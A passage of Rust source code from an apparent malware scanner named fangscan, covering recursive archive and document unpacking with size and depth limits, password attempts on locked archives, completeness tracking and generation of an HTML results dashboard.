        list(f.network.iter().map(|n| json_str(n)).collect()),
        list(f.touched.iter().map(|t| json_str(t)).collect()),
        json_str(&f.hash),
        list(f.unchecked.iter().map(|u| json_str(&issue_message(u))).collect()),
    )
}

/// The report page, with a slot for the data.
fn template() -> &'static str {
    static PAGE: OnceLock<String> = OnceLock::new();
    PAGE.get_or_init(|| include_str!("dashboard.html").replacen("__FANGSCAN_WORDS__", include_str!("words.js"), 1))
}

/// The HTML dashboard with this scan's results embedded as JSON.
fn dashboard(roots: &[PathBuf], files: &[PathBuf], bytes: u64, elapsed: Duration, found: &[Finding], unchecked: &[(String, String)]) -> String {
    let list = |items: Vec<String>| format!("[{}]", items.join(","));
    let findings = found.iter().map(finding_json).collect();
    let generated = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_secs());
    let counts = completeness_counts(files, unchecked);
    let complete = unchecked.is_empty();
    let data = format!(
        r#"{{"roots":{},"files":{},"bytes":{bytes},"seconds":{:.2},"generated":{generated},"malware":{MALWARE},"evasive":{},"techniques":{{{}}},"findings":{},"unchecked":{},"completeness":{{"complete":{complete},"fully_scanned_files":{},"issues_by_status":{{"partially_scanned":{},"not_scanned":{},"unsupported":{},"failed":{}}}}}}}"#,
        list(roots.iter().map(|r| json_str(&r.display().to_string())).collect()),
        files.len(),
        elapsed.as_secs_f64(),
        json_str(EVASIVE),
        techniques_json(),
        list(findings),
        list(unchecked.iter().map(|(at, why)| format!("[{},{}]", json_str(at), json_str(&issue_message(why)))).collect()),
        counts.fully_scanned_files,
        counts.partially_scanned,
        counts.not_scanned,
        counts.unsupported,
        counts.failed,
    );
    template().replacen("__FANGSCAN_DATA__", &data, 1)
}

/// A scan that was stopped leaves its temporary copies behind, which can be malware: remove those of earlier runs.
fn clean_up() {
    let old = |e: &fs::DirEntry| e.metadata().and_then(|m| m.modified()).is_ok_and(|t| t.elapsed().is_ok_and(|e| e.as_secs() > 3600));
    for entry in fs::read_dir(env::temp_dir()).into_iter().flatten().flatten() {
        let name = entry.file_name().to_string_lossy().into_owned();
        if name.starts_with("fangscan-zip-") && old(&entry) {
            let _ = fs::remove_dir_all(entry.path());
        } else if name.starts_with("fangscan-js-") && old(&entry) {
            let _ = fs::remove_file(entry.path());
        } else if name.starts_with("fangscan-worker-") && old(&entry) {
            let _ = fs::remove_dir_all(entry.path()); // a parser worker's (see contain::worker_folder)
        }
    }
}

/// Every regular file under `root`; enumeration failures and deliberately skipped paths are reported.
fn walk(root: &Path, out: &mut Vec<PathBuf>, issues: &mut Vec<(String, String)>) {
    walk_with(root, out, issues, |path| fs::read_dir(path).map(|entries| entries.map(|entry| entry.map(|e| e.path())).collect()));
}

fn walk_with(
    root: &Path,
    out: &mut Vec<PathBuf>,
    issues: &mut Vec<(String, String)>,
    mut read_directory: impl FnMut(&Path) -> std::io::Result<Vec<std::io::Result<PathBuf>>>,
) {
    let mut stack = vec![root.to_path_buf()];
    while let Some(path) = stack.pop() {
        if INTERRUPTED.load(Relaxed) {
            issues.push((path.display().to_string(), "not scanned: scan interrupted during root discovery".into()));
            issues.extend(stack.drain(..).map(|p| (p.display().to_string(), "not scanned: scan interrupted during root discovery".into())));
            break;
        }
        let meta = match fs::symlink_metadata(&path) {
            Ok(meta) => meta,
            Err(e) => {
                issues.push((path.display().to_string(), format!("not scanned: cannot inspect path: {e}")));
                continue;
            }
        };
        if meta.is_dir() {
            match read_directory(&path) {
                Ok(entries) => {
                    for entry in entries {
                        match entry {
                            Ok(entry) => stack.push(entry),
                            Err(e) => issues.push((path.display().to_string(), format!("not scanned: cannot enumerate directory entry: {e}"))),
                        }
                    }
                }
                Err(e) => issues.push((path.display().to_string(), format!("not scanned: cannot enumerate directory: {e}"))),
            }
        } else if meta.is_file() {
            out.push(path);
        } else if meta.file_type().is_symlink() {
            issues.push((path.display().to_string(), "unsupported: symbolic links and junctions are deliberately not followed".into()));
        } else {
            issues.push((path.display().to_string(), "unsupported: not a regular file or directory".into()));
        }
    }
}

/// Completeness describes inspection coverage, never a malware verdict.
/// Fully scanned means every configured check for the recognized format completed; it does not prove a file safe.
#[derive(Clone, Copy, Debug, Eq, PartialEq)]
enum InspectionStatus {
    FullyScanned,
    PartiallyScanned,
    NotScanned,
    Unsupported,
    Failed,
}

impl InspectionStatus {
    fn key(self) -> &'static str {
        match self {
            Self::FullyScanned => "fully_scanned",
            Self::PartiallyScanned => "partially_scanned",
            Self::NotScanned => "not_scanned",
            Self::Unsupported => "unsupported",
            Self::Failed => "failed",
        }
    }

    fn label(self) -> &'static str {
        match self {
            Self::FullyScanned => "fully scanned",
            Self::PartiallyScanned => "partially scanned",
            Self::NotScanned => "not scanned",
            Self::Unsupported => "unsupported",
            Self::Failed => "failed",
        }
    }
}

fn issue_status(reason: &str) -> InspectionStatus {
    if reason.starts_with("only partly checked:")
        || reason.starts_with("partially scanned:")
        || reason.contains("timed out")
        || reason.contains("static checks only")
        || reason.contains("only partly seen")
    {
        InspectionStatus::PartiallyScanned
    } else if reason.starts_with("not scanned:") {
        InspectionStatus::NotScanned
    } else if reason.starts_with("unsupported:") {
        InspectionStatus::Unsupported
    } else {
        InspectionStatus::Failed
    }
}

fn issue_label(reason: &str) -> &'static str {
    issue_status(reason).label()
}

fn issue_key(reason: &str) -> &'static str {
    issue_status(reason).key()
}

fn live_issue(at: &str, reason: &str) -> String {
    let place = at.replace(['\r', '\n', '|'], " ");
    let message = issue_message(reason).replace(['\r', '\n'], " ");
    format!("?{place}|{message}")
}

fn issue_message(reason: &str) -> String {
    if ["partially scanned:", "not scanned:", "unsupported:", "failed:"].iter().any(|prefix| reason.starts_with(prefix)) {
        reason.to_string()
    } else {
        format!("{}: {reason}", issue_label(reason))
    }
}

struct CompletenessCounts {
    fully_scanned_files: usize,
    partially_scanned: usize,
    not_scanned: usize,
    unsupported: usize,
    failed: usize,
}

fn completeness_counts(files: &[PathBuf], issues: &[(String, String)]) -> CompletenessCounts {
    let incomplete: BTreeSet<String> = issues.iter().map(|(at, _)| at.split(" > ").next().unwrap_or(at).to_string()).collect();
    let fully_scanned_files = files.iter().filter(|file| !incomplete.contains(&file.display().to_string())).count();
    let mut counts = CompletenessCounts { fully_scanned_files, partially_scanned: 0, not_scanned: 0, unsupported: 0, failed: 0 };
    for (_, reason) in issues {
        match issue_key(reason) {
            "partially_scanned" => counts.partially_scanned += 1,
            "not_scanned" => counts.not_scanned += 1,
            "unsupported" => counts.unsupported += 1,
            _ => counts.failed += 1,
        }
    }
    counts
}

fn interrupted_items(files: &[PathBuf], completed: &[AtomicBool]) -> Vec<(String, String)> {
    files
        .iter()
        .enumerate()
        .filter(|(index, _)| !completed[*index].load(Relaxed))
        .map(|(_, path)| (path.display().to_string(), "not scanned: scan interrupted before this file was reached".into()))
        .collect()
}

/// How many ZIPs inside each other are opened, unless settings.txt says otherwise (10 at most).
const ZIP_DEPTH: usize = 3;
/// What may be unpacked from one ZIP: per file, and in total with the ZIPs in it. Bigger files get name checks only.
const MAX_ENTRY: usize = 64 << 20;
const MAX_UNPACKED: u64 = 512 << 20;
/// 7z files are unpacked in one go, in memory.
const MAX_FOLDER: u64 = 256 << 20;
const UNPACK_TIME: Duration = Duration::from_secs(60);

fn is_archive(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    // .001, .r00 and .z01 are parts of split ones.
    let part = name.rsplit_once('.').is_some_and(|(_, e)| {
        e.len() == 3 && e.trim_start_matches(['r', 'z']).bytes().all(|b| b.is_ascii_digit()) && e[1..].bytes().all(|b| b.is_ascii_digit())
    });
    part || [".zip", ".rar", ".7z", ".iso", ".img", ".cab", ".vhd", ".vhdx"].iter().any(|e| name.ends_with(e))
}

fn is_document(name: &str) -> bool {
    name.rsplit_once('.').is_some_and(|(_, e)| DOCUMENT_EXTS.contains(&e.to_ascii_lowercase().as_str()))
}

/// Everything fangscan looks at in one file: its name, its contents and, with `unpack`, what is inside it. One crafted
/// file must not end the whole scan: a parser that panics becomes a note that the file was not checked.
fn check(path: &Path, sandbox: bool, unpack: bool, bytes: &AtomicU64) -> Vec<Finding> {
    let checked = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        let mut hits: Vec<Finding> = scan_file(path, sandbox, bytes).into_iter().collect();
        if unpack {
            for more in scan_zip(path, sandbox, bytes) {
                // What its name and its contents say about a file belongs together.
                match hits.iter_mut().find(|f| f.path == more.path && f.inside == more.inside) {
                    Some(f) => f.merge(more),
                    None => hits.push(more),
                }
            }
        }
        hits
    }));
    checked.unwrap_or_else(|_| {
        let mut f = Finding { path: path.to_path_buf(), ..Finding::default() };
        f.unchecked.push("internal error while reading it (a parser failed); nothing about it is known".into());
        vec![f]
    })
}

/// Whether to look inside this archive or document: a split archive is checked once, whichever of its parts comes first.
fn first_part(path: &Path) -> bool {
    let parts = archive::parts(path);
    static DONE: Mutex<BTreeSet<PathBuf>> = Mutex::new(BTreeSet::new());
    parts.len() <= 1 || lock(&DONE).insert(parts[0].clone())
}

/// Everything suspicious inside an archive.
fn scan_zip(path: &Path, sandbox: bool, bytes: &AtomicU64) -> Vec<Finding> {
    let parts = archive::parts(path);
    // People know a split ZIP by its last part, and the others by their first.
    let path = parts.iter().find(|p| p.extension().is_some_and(|e| e.eq_ignore_ascii_case("zip"))).unwrap_or(&parts[0]).as_path();
    static COUNT: AtomicUsize = AtomicUsize::new(0);
    let dir = env::temp_dir().join(format!("fangscan-zip-{}-{}", std::process::id(), COUNT.fetch_add(1, Relaxed)));
    static DEPTH: OnceLock<usize> = OnceLock::new();
    let max_depth = *DEPTH.get_or_init(|| local::setting("zip-depth", ZIP_DEPTH).min(10));
    if max_depth == 0 && !is_document(&path.to_string_lossy()) {
        let mut f = Finding { path: path.to_path_buf(), ..Finding::default() };
        f.unchecked.push("not scanned: archive inspection is disabled by the zip-depth setting".into());
        return vec![f];
    }
    let mut z =
        Unzip { dir, max_depth, too_deep: false, files: 0, budget: MAX_UNPACKED, passwords: passwords(), tries: 2000, sandbox, bytes, found: Vec::new() };
    if fs::create_dir(&z.dir).is_err() {
        let mut f = Finding::default();
        f.unchecked.push("could not make a temporary folder to look inside it".into());
        return vec![f];
    }
    // Removed even when a parser panics: the copies in it can be malware.
    let _gone = TempDir(z.dir.clone());
    z.scan(&parts, &path.file_name().unwrap_or_default().to_string_lossy(), "", 1);
    if z.budget == 0 {
        let mut f = Finding::default();
        f.unchecked.push(format!("only partly checked: more than {} MB would have to be unpacked", MAX_UNPACKED >> 20));
        z.found.push(f);
    }
    for f in &mut z.found {
        f.path = path.to_path_buf();
    }
    shorten(z.found, path)
}

/// The worst findings in an archive, and a bounded number of notes about what could not be checked in it: whoever made
/// the archive chooses how many files are in it, and must not be able to bury a finding under them.
fn shorten(mut found: Vec<Finding>, path: &Path) -> Vec<Finding> {
    const FLAGGED: usize = 50;
    const NOTES: usize = 20;
    found.sort_by(|a, b| b.score.cmp(&a.score));
    let mut kept = Vec::new();
    let mut notes: Vec<(InspectionStatus, usize)> = Vec::new();
    for f in found {
        if f.score >= SUSPICIOUS && kept.len() < FLAGGED {
            kept.push(f);
            continue;
        }
        // A file that should have been checked is never counted among those fangscan has no checks for.
        let statuses = || f.unchecked.iter().map(|why| issue_status(why));
        let Some(status) = statuses().find(|s| *s != InspectionStatus::Unsupported).or_else(|| statuses().next()) else { continue };
        let at = notes.iter().position(|n| n.0 == status).unwrap_or_else(|| {
            notes.push((status, 0));
            notes.len() - 1
        });
        notes[at].1 += 1;
        if notes[at].1 <= NOTES {
            kept.push(f);
        }
    }
    for (status, n) in notes.into_iter().filter(|n| n.1 > NOTES) {
        let mut f = Finding { path: path.to_path_buf(), ..Finding::default() };
        f.unchecked.push(format!("{}: {} more files in it, not listed one by one", status.label(), n - NOTES));
        kept.push(f);
    }
    kept
}

/// What malware in locked ZIPs is usually locked with, so that people can open it and mail scanners can't.
const COMMON: &[&str] = &["infected", "malware", "virus", "password", "pass", "1234", "12345", "123456", "0000", "1111", "admin", "2024", "2025", "2026"];

/// The password the user gave, if any, then the common ones. It comes in the environment, where other users can't see it.
fn passwords() -> Vec<String> {
    let given = env::var("FANGSCAN_PASSWORD").ok().filter(|p| !p.is_empty());
    given.into_iter().chain(COMMON.iter().map(|p| p.to_string())).collect()
}

/// Words that could be a password: it has to be somewhere the victim can read it.
fn add_passwords(known: &mut Vec<String>, text: &str) {
    let parts = text.split(|c: char| c.is_whitespace() || "\"'`<>()[]{},;:=_.-".contains(c)).chain(text.split_whitespace());
    for word in parts.flat_map(|w| [w, w.trim_matches(|c: char| c.is_ascii_punctuation())]) {
        if (3..=40).contains(&word.len()) && known.len() < 300 && !known.iter().any(|k| k == word) {
            known.push(word.to_string());
        }
    }
}

struct Unzip<'a> {
    /// The few files that Windows or Java must read themselves are unpacked here, one at a time and under a number
    /// instead of their name, so a double-click can't start one.
    dir: PathBuf,
    max_depth: usize,
    too_deep: bool,
    files: usize,
    budget: u64,
    /// Tried on locked files; the one that worked last comes first.
    passwords: Vec<String>,
    tries: usize,
    sandbox: bool,
    bytes: &'a AtomicU64,
    found: Vec<Finding>,
}

impl Unzip<'_> {
    /// Opens a locked file if one of the passwords fits.
    fn unlock(&mut self, file: &mut archive::Source, entry: &archive::Entry) -> Option<Vec<u8>> {
        let body = archive::locked_body(file, entry, MAX_ENTRY)?;
        for i in 0..self.passwords.len().min(self.tries) {
            self.tries -= 1;
            if let Some(data) = archive::unlock(entry, &body, &self.passwords[i], MAX_ENTRY) {
                self.passwords.swap(0, i);
                return Some(data);
            }
        }
        None
    }

    /// `name` is what the archive in `parts` is called.
    fn scan(&mut self, parts: &[PathBuf], name: &str, prefix: &str, depth: usize) {
        let Some(mut file) = archive::Source::open(parts) else {
            return self.broken(prefix, "could not be opened");
        };
        add_passwords(&mut self.passwords, name);
        let mut all = Contents { prefix, depth, ..Contents::default() };
        if is_document(name) {
            self.document(&mut file, &parts[0], name, &mut all);
            self.found.extend(all.hits.into_iter().map(|h| h.0).filter(|f| f.score >= SUSPICIOUS || !f.unchecked.is_empty()));
            return self.next(all.archives, prefix, depth);
        }
        match archive::kind(&mut file) {
            archive::Kind::Zip => self.zip(&mut file, &mut all),
            archive::Kind::SevenZip => self.seven_zip(&mut file, &mut all),
            archive::Kind::Rar => self.rar(&mut file, &mut all),
            archive::Kind::Cab => self.cab(&mut file, &mut all),
            archive::Kind::Disk => {
                let files = disk::files(&mut file);
                self.disc(&mut file, files.map(|f| (f, false)), &mut all);
            }
            archive::Kind::HalfDisk => all.unread.push("it only holds the changes to another disk".into()),
            archive::Kind::Disc => {
                let files = disc::files(&mut file);
                self.disc(&mut file, files, &mut all);
            }
        }
        if all.broken {
            self.broken(prefix, "is damaged or of a kind fangscan can't read");
        }
        for (mut f, script) in all.hits {
            if all.files == 1 && script {
                f.add(2, "the only file in its archive, a common mail trick", "");
            }
            self.found.extend(Some(f).filter(|f| f.score >= SUSPICIOUS || !f.unchecked.is_empty()));
        }
        for (reason, mut names) in [
            ("locked with a password, with a program or script inside", all.locked),
            ("can't be unpacked to check, with a program or script inside", all.unread),
        ] {
            let technique = if reason.starts_with("locked") { "T1027.013" } else { "" };
            if !names.is_empty() {
                let mut f = Finding { inside: prefix.trim_end_matches(" > ").to_string(), ..Finding::default() };
                f.add(3, reason, technique);
                f.unchecked.push(format!("not scanned: {reason}"));
                names.truncate(8);
                f.evidence = names;
                self.found.push(f);
            }
        }
        // Last, so that every note in this archive has been read for passwords.
        self.next(all.archives, prefix, depth);
    }

    fn next(&mut self, archives: Vec<(PathBuf, String)>, prefix: &str, depth: usize) {
        for (copy, name) in archives {
            let last = name.rsplit('\\').next().unwrap_or("");
            let prefix = format!("{prefix}{name} > ");
            self.scan(std::slice::from_ref(&copy), last, &prefix, depth + 1);
            let _ = fs::remove_file(&copy);
        }
    }

    /// Looks into a document: its macros or scripts, the files in it, and what it fetches.
    fn document(&mut self, file: &mut archive::Source, path: &Path, name: &str, all: &mut Contents) {
        let size = file.length();
        if size > MAX_ENTRY as u64 {
            let mut f = Finding { inside: all.prefix.trim_end_matches(" > ").to_string(), ..Finding::default() };
            f.unchecked.push(format!("only partly checked: document exceeds the {} MB parser limit", MAX_ENTRY >> 20));
            all.hits.push((f, false));
            return;
        }
        let start = archive::piece(file, 0, 1024).unwrap_or_default();
        let pdf = start.windows(5).any(|w| w == b"%PDF-");
        let mut f = Finding { inside: all.prefix.trim_end_matches(" > ").to_string(), ..Finding::default() };
        let (mut guessed, mut locked) = (false, false);
        let seen = if pdf {
            let data = archive::piece(file, 0, size).unwrap_or_default();
            match pdf::look(&data, "") {
                Err(archive::Fault::Locked) => {
                    let seen = self.try_passwords(|p| pdf::look(&data, p).ok());
                    guessed = seen.is_some() && self.guessed();
                    // Banks and doctors send these every day. So only someone who asks about this very file hears of it.
                    locked = seen.is_none() && all.depth == 1 && asked(path);
                    seen
                }
                seen => seen.ok(),
            }
        } else if start.starts_with(office::OLE) {
            let data = archive::piece(file, 0, size).unwrap_or_default();
            if office::Ole::new(&data).is_some_and(|o| o.is_lock()) {
                let mut open = office::unlock(&data, office::BUILT_IN).ok();
                if open.is_some() {
                    f.add(1, "locked with a password that Office knows itself, which only keeps scanners out", "T1027");
                } else {
                    open = self.try_passwords(|p| office::unlock(&data, p).ok());
                    guessed = open.is_some() && self.guessed();
                }
                locked = open.is_none();
                open.and_then(|data| {
                    let copy = self.dir.join("document");
                    fs::write(&copy, data).ok()?;
                    let seen = archive::Source::open(std::slice::from_ref(&copy)).map(|mut s| office::look(&mut s, name));
                    let _ = fs::remove_file(&copy);
                    seen
                })
            } else {
                Some(office::look(file, name))
            }
        } else if start.starts_with(b"PK") {
            Some(office::look(file, name))
        } else {
            None
        };
        if locked {
            f.add(3, "locked with a password, so nobody can look inside", "T1027.013");
        }
        if let Some(seen) = seen {
            for (weight, why, technique) in seen.reasons {
                f.add(weight, &why, technique);
            }
            f.evidence = seen.evidence;
            if !seen.macros.is_empty() {
                // The same rules as for scripts of their own. They aren't run, as they need Office or a PDF reader.
                self.files += 1;
                let copy = self.dir.join(self.files.to_string());
                if let Some(script) = scan_as(&copy, Some(seen.macros.as_bytes()), if pdf { "script.js" } else { "macro.vbs" }, false, self.bytes) {
                    f.merge(script);
                }
                let _ = fs::remove_file(&copy);
            }
            if f.score >= SUSPICIOUS && f.reasons.iter().any(|r| r.1 == office::RUNS_ITSELF && r.0 == 0) {
                f.add(2, "which starts by itself", "");
            }
            for link in &seen.links {
                indicators(link, &mut f.indicators);
            }
            if f.indicators.iter().any(|address| local::lists().is_bad_address(address)) {
                f.add(10, "contacts an address on your list of bad ones", "");
            }
            for (name, data) in seen.files {
                let name = archive::clean(&name);
                let before = all.hits.len();
                self.one(all, &name, &data, false, Some(data.len() as u64));
                if What::of(&name).runs || is_program(&data) {
                    if all.hits.len() == before {
                        all.hits.push((Finding { inside: format!("{}{name}", all.prefix), ..Finding::default() }, false));
                    }
                    all.hits[before].0.add(3, "hidden in a document", "T1027.009");
                }
            }
        }
        if guessed && f.score > 0 {
            f.add(2, "locked to keep scanners out, with a password that is easy to find", "T1027");
        }
        all.hits.push((f, false));
    }

    fn cab(&mut self, file: &mut archive::Source, all: &mut Contents) {
        let Some((files, folders)) = cab::read(file) else { return all.broken = true };
        all.files = files.len();
        for (i, folder) in folders.iter().enumerate() {
            let items: Vec<_> = files.iter().filter(|f| f.place.is_some_and(|p| p.0 == i)).collect();
            let size = items.iter().map(|f| f.place.map_or(0, |p| p.1) + f.size).max().unwrap_or(0);
            let max = self.budget.min(MAX_FOLDER);
            let data = if size <= max { folder.unpack(file, max as usize) } else { None };
            self.budget = self.budget.saturating_sub(data.as_ref().map_or(0, |d| d.len() as u64));
            let part = |f: &cab::File| f.place.and_then(|(_, at)| data.as_ref()?.get(at as usize..(at + f.size) as usize));
            items.iter().filter(|f| f.name.to_ascii_lowercase().ends_with(".txt")).take(20).for_each(|f| self.note(&f.name, part(f).unwrap_or_default()));
            for item in items {
                if part(item).is_none() && size <= MAX_FOLDER {
                    all.miss(&item.name);
                }
                let data = part(item).unwrap_or_default();
                self.one(all, &item.name, data, false, Some(item.size as u64));
            }
        }
    }

    fn zip(&mut self, file: &mut archive::Source, all: &mut Contents) {
        let Some(mut entries) = archive::entries(file) else { return all.broken = true };
        entries.retain(|e| !e.name.ends_with('\\'));
        for entry in entries.iter().filter(|e| e.name.to_ascii_lowercase().ends_with(".txt")).take(20) {
            let note = archive::read(file, entry, HEADER as usize).unwrap_or_default();
            self.note(&entry.name, &note);
        }
        for entry in &entries {
            let is = What::of(&entry.name);
            all.files += 1;
            all.inflated(&entry.name, entry.size, entry.packed);
            // Documents and pictures only get their start checked, unless it is a program's or there are hashes to compare.
            let start =
                if !is.known() || is.lure && !is.document && local::lists().bad.is_empty() { archive::read(file, entry, HEADER as usize) } else { None };
            let program = start.as_ref().is_some_and(|d| is_program(d));
            if !is.known() && !program {
                let mut f = Finding { inside: format!("{}{}", all.prefix, entry.name), ..Finding::default() };
                f.unchecked.push("unsupported: this archive entry has no content inspector".into());
                all.hits.push((f, false));
                continue;
            }
            let data = if self.budget == 0 {
                None
            } else if entry.locked {
                self.unlock(file, entry)
            } else if program || start.is_none() && entry.size <= MAX_ENTRY as u64 {
                archive::read(file, entry, MAX_ENTRY)
            } else {
                start
            };
            if entry.locked && data.is_none() {
                all.lock(&entry.name);
            }
            let guessed = entry.locked && data.is_some() && self.guessed();
            if !entry.locked && data.is_none() && entry.size <= MAX_ENTRY as u64 && self.budget > 0 {
                all.miss(&entry.name);
            }
            let data = data.unwrap_or_default();
            self.budget = self.budget.saturating_sub(data.len() as u64);
            self.one(all, &entry.name, &data, guessed, Some(entry.size));
        }
    }

    /// The files of a disc or disk image. `unsure`: there may be others.
    fn disc(&mut self, file: &mut archive::Source, files: Option<(Vec<disc::File>, bool)>, all: &mut Contents) {
        let Some((files, unsure)) = files else { return all.broken = true };
        if unsure {
            all.unread.push("Windows may show other files than fangscan can read".into());
        }
        all.files = files.len();
        for f in files {
            let mut read = |max: u64| {
                let mut data = f.here.clone().unwrap_or_default();
                for &(at, size) in &f.parts {
                    let size = size.min(max.saturating_sub(data.len() as u64));
                    if at == disc::ZEROS { data.resize(data.len() + size as usize, 0) } else { data.extend(archive::piece(file, at, size)?) }
                }
                Some(data)
            };
            if f.unreadable {
                all.miss(&f.name);
                self.one(all, &f.name, &[], false, Some(f.size));
                continue;
            }
            let is = What::of(&f.name);
            let start = read(HEADER).unwrap_or_default();
            let whole = is.code || is.archive || is.document || is_program(&start) || is.lure && !local::lists().bad.is_empty();
            let data = if whole && f.size <= self.budget.min(MAX_ENTRY as u64) { read(f.size).unwrap_or_default() } else { start };
            self.budget = self.budget.saturating_sub(data.len() as u64);
            if f.name.to_ascii_lowercase().ends_with(".txt") {
                self.note(&f.name, &data);
            }
            // Only the start of a big program: its name still gets checked.
            let data = if whole && (data.len() as u64) < f.size { &[] } else { data.as_slice() };
            self.one(all, &f.name, data, false, Some(f.size));
        }
    }

    fn seven_zip(&mut self, file: &mut archive::Source, all: &mut Contents) {
        let mut guessed = false;
        let mut list = sevenzip::read(file, None);
        if matches!(list, Err(archive::Fault::Locked)) {
            list = self.try_passwords(|p| sevenzip::read(file, Some(p)).ok()).ok_or(archive::Fault::Locked);
            guessed = list.is_ok() && self.guessed();
        }
        let list = match list {
            Ok(list) => list,
            Err(archive::Fault::Locked) => return all.locked.push(HIDDEN_NAMES.into()),
            Err(archive::Fault::Broken) => return all.broken = true,
        };
        all.files = list.items.len();
        // Unpacking needs all of it in memory at once, so big ones take turns.
        static BIG: Mutex<()> = Mutex::new(());
        for (i, folder) in list.folders.iter().enumerate() {
            let items: Vec<_> = list.items.iter().filter(|item| item.place.is_some_and(|p| p.0 == i)).collect();
            items.iter().for_each(|item| all.inflated(&item.name, item.size, list.packed(i)));
            let max = self.budget.min(MAX_FOLDER);
            let _turn = (folder.size > 32 << 20).then(|| lock(&BIG));
            let mut data = if folder.size > max { Err(archive::Fault::Broken) } else { list.unpack(file, i, None, max) };
            if matches!(data, Err(archive::Fault::Locked)) {
                data = self.try_passwords(|p| list.unpack(file, i, Some(p), max).ok()).ok_or(archive::Fault::Locked);
                guessed |= data.is_ok() && self.guessed();
            }
            let data = match data {
                Ok(data) => data,
                Err(fault) => {
                    for item in items {
                        if fault == archive::Fault::Locked {
                            all.lock(&item.name)
                        } else if folder.size <= MAX_FOLDER {
                            all.miss(&item.name)
                        }
                        self.one(all, &item.name, &[], false, Some(item.size)); // its name may tell enough
                    }
                    continue;
                }
            };
            self.budget = self.budget.saturating_sub(data.len() as u64);
            let part = |item: &sevenzip::Item| item.place.and_then(|(_, at)| data.get(at as usize..(at + item.size) as usize)).unwrap_or_default();
            items.iter().filter(|i| i.name.to_ascii_lowercase().ends_with(".txt")).take(20).for_each(|i| self.note(&i.name, part(i)));
            for item in items {
                self.one(all, &item.name, part(item), guessed, Some(item.size));
            }
        }
    }

    fn rar(&mut self, file: &mut archive::Source, all: &mut Contents) {
        let mut password = None;
        let mut list = rar::read(file, None);
        if matches!(list, Err(archive::Fault::Locked)) {
            list = self.try_passwords(|p| rar::read(file, Some(p)).ok()).ok_or(archive::Fault::Locked);
            password = list.is_ok().then(|| self.passwords[0].clone());
        }
        let list = match list {
            Ok(list) => list,
            Err(archive::Fault::Locked) => return all.locked.push(HIDDEN_NAMES.into()),
            Err(archive::Fault::Broken) => return all.broken = true,
        };
        all.files = list.items.len();
        list.items.iter().filter(|i| i.size < u64::MAX).for_each(|i| all.inflated(&i.name, i.size, i.packed()));
        // Tried on the smallest locked file, as some can only be tested by unpacking them.
        let smallest =
            (0..list.items.len()).filter(|&i| list.items[i].locked && list.items[i].whole && list.items[i].size > 0).min_by_key(|&i| list.items[i].size);
        if let Some(i) = smallest.filter(|_| password.is_none()) {
            password = self.try_passwords(|p| list.opens(file, i, p, worker::tar).then_some(())).map(|_| self.passwords[0].clone());
        }
        let guessed = password.is_some() && self.guessed();
        let mut room = self.budget;
        let mut pick: Vec<bool> = list
            .items
            .iter()
            .map(|item| {
                let fits = item.size <= room.min(MAX_ENTRY as u64) && (!item.locked || password.is_some());
                room -= if fits { item.size } else { 0 };
                fits
            })
            .collect();
        // In a solid archive every file needs the ones before it, so one that stays locked blocks the rest.
        if list.solid && list.items.iter().any(|i| i.locked) && password.is_none() {
            pick.fill(false);
        }
        self.budget = room;
        let mut seen = vec![false; pick.len()];
        if pick.contains(&true) {
            list.unpack(file, &pick, password.as_deref(), worker::tar, UNPACK_TIME, &mut |i, data| {
                seen[i] = true;
                let name = &list.items[i].name;
                if name.to_ascii_lowercase().ends_with(".txt") {
                    self.note(name, data);
                }
                self.one(all, name, data, guessed && list.items[i].locked, Some(list.items[i].size));
            });
        }
        for (i, item) in list.items.iter().enumerate().filter(|(i, _)| !seen[*i]) {
            if item.locked {
                all.lock(&item.name);
            } else if pick[i] && item.whole {
                all.miss(&item.name);
            }
            self.one(all, &item.name, &[], false, Some(item.size));
        }
    }

    /// An archive or document whose own structure could not be read: nothing in it was checked.
    fn broken(&mut self, prefix: &str, how: &str) {
        let mut f = Finding { inside: prefix.trim_end_matches(" > ").to_string(), ..Finding::default() };
        f.unchecked.push(format!("its contents were not checked: it {how}"));
        self.found.push(f);
    }

    /// Text next to a locked file often says what the password is.
    fn note(&mut self, name: &str, text: &[u8]) {
        add_passwords(&mut self.passwords, name);
        add_passwords(&mut self.passwords, &decode(&text[..text.len().min(HEADER as usize)]));
    }

    /// The first password that `open` accepts, which then comes first. These checks are slow on purpose, so fewer are tried.
    fn try_passwords<T>(&mut self, mut open: impl FnMut(&str) -> Option<T>) -> Option<T> {
        for i in 0..self.passwords.len() {
            self.tries = self.tries.checked_sub(20)?;
            if let Some(opened) = open(&self.passwords[i]) {
                self.passwords.swap(0, i);
                return Some(opened);
            }
        }
        None
    }

    /// Whether the password that just worked was lying in plain sight, and not given by the user.
    fn guessed(&self) -> bool {
        env::var("FANGSCAN_PASSWORD").ok().as_ref() != self.passwords.first()
    }

    /// Checks one file of an archive.
    fn one(&mut self, all: &mut Contents, full_name: &str, data: &[u8], guessed: bool, expected_size: Option<u64>) {
        let is = What::of(full_name);
        if !is.known() && !is_program(data) {
            let mut f = Finding { inside: format!("{}{full_name}", all.prefix), ..Finding::default() };
            f.unchecked.push("unsupported: this archive entry has no content inspector".into());
            all.hits.push((f, false));
            return;
        }
        self.files += 1;
        let copy = self.dir.join(self.files.to_string());
        let short = expected_size.is_some_and(|size| size > data.len() as u64);
        if let Some(mut f) = scan_as(&copy, Some(data), &is.name, self.sandbox, self.bytes).filter(|f| f.score > 0 || !f.unchecked.is_empty() || short) {
            f.inside = format!("{}{full_name}", all.prefix);
            if short {
                f.unchecked.push(format!("only partly checked: read {} of {} archive-entry bytes", data.len(), expected_size.unwrap()));
            }
            if guessed {
                f.add(2, "locked to keep scanners out, with a password that is easy to find", "T1027");
            }
            if full_name.split('\\').any(|part| part == "..") {
                f.add(3, "tries to unpack outside its folder", "");
            }
            all.hits.push((f, is.script));
        }
        if (is.archive && all.depth < self.max_depth || is.document) && !data.is_empty() && fs::write(&copy, data).is_ok() {
            return all.archives.push((copy, full_name.to_string()));
        }
        let _ = fs::remove_file(&copy);
        // Not opening it must not mean not mentioning it. With a low limit set by the user, this would be normal.
        if is.archive && all.depth >= self.max_depth && all.depth >= ZIP_DEPTH && !self.too_deep {
            self.too_deep = true;
            let mut f = Finding { inside: format!("{}{full_name}", all.prefix), ..Finding::default() };
            f.add(3, "more archives inside each other than fangscan opens", "T1027");
            f.unchecked.push("partially scanned: nested archive exceeded the configured inspection depth".into());
            self.found.push(f);
        }
    }
}

const HIDDEN_NAMES: &str = "even the names of the files inside are locked";

